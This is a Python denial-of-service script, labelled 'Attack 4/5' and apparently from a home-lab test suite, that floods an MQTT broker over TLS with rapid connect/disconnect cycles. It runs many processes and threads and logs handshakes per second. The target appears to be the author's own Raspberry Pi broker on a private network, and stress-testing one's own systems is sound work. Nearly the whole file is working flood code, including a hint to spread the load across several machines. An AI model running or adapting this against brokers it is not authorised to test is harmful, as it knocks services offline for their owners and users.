#!/usr/bin/env python3
"""
Attack 4/5: TLS connection-handshake exhaustion (MQTT 3.1.1).

Churn: connect/disconnect as fast as possible from many processes x threads,
all as the single pinned "guest" account. Each attempt pays a full TLS
handshake + MQTT CONNECT (so the broker runs the dynsec auth / role lookup),
then drops. Targets CPU.

Preflight: one MQTT 3.1.1 CONNACK check before the attack starts.

Run directly from this folder: uv run python3 connection_exhaustion.py
"""

import sys
import threading
import time
from multiprocessing import Event, Process
from multiprocessing.synchronize import Event as EventType

from attacks.attacks_utils import get_password, make_client, preflight
import os
import signal

BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

PROCESSES        = (os.cpu_count() or 4) * 2  # OS processes (use every core)
WORKERS_PER_PROC = 40                         # reconnect threads per process
STATS_INTERVAL   = 5                          # seconds between per-process stats


def _churn_worker(password: str, stop: EventType, stats: dict[str, int]) -> None:
    """One worker's job. Keeps connect -> disconnect new clients until stop is triggered"""
    while not stop.is_set():
        stats["attempts"] += 1
        client = None
        try:
            client = make_client(USER, password, client_id=USER, ca_file_path=CA_FILE)
            client.connect(HOSTNAME, PORT, keepalive=10)
            stats["ok"] += 1
        except Exception:
            stats["failed"] += 1
            time.sleep(0.05)                    # backoff so a dead broker won't spin hot
        finally:
            # Disconnects successful clients
            if client is not None:
                try:
                    client.disconnect()
                except Exception:
                    pass

def _run_churn(proc_index: int, password: str, stop: EventType) -> None:
    """Run churn attack on one process with pid: proc_index. Run with 'WORKERS_PER_PROC' threads."""
    signal.signal(signal.SIGINT, signal.SIG_IGN)   # Ctrl+C handled by main
    stats: list[dict[str, int]] = [dict(attempts=0, ok=0, failed=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_churn_worker, args=(password, stop, s), daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} churn workers running.", file=sys.stderr, flush=True)
    last_t, last_ok = time.monotonic(), 0
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        a = sum(s["attempts"] for s in stats)
        ok = sum(s["ok"] for s in stats)
        f = sum(s["failed"] for s in stats)
        now = time.monotonic()
        rate = (ok - last_ok) / (now - last_t) if now > last_t else 0
        print(f"[proc {proc_index}] attempts={a} ok={ok} failed={f} "
              f"handshakes/s={rate:.0f}", file=sys.stderr, flush=True)
        last_t, last_ok = now, ok

def main() -> None:
    password = get_password(USER)
    total = PROCESSES * WORKERS_PER_PROC

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target   : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(" Mode     : CHURN (handshake flood)", file=sys.stderr, flush=True)
    print(f" Fan-out  : {PROCESSES} procs x {WORKERS_PER_PROC}/proc = {total}", file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(HOSTNAME, PORT, USER, password, CA_FILE):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    procs = [Process(target=_run_churn, args=(i, password, stop)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {PROCESSES} processes up. Ctrl+C to stop.", file=sys.stderr, flush=True)
    # For counts past one host's `ulimit -n`, raise it or spread over machines.
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()

if __name__ == "__main__":
    main()
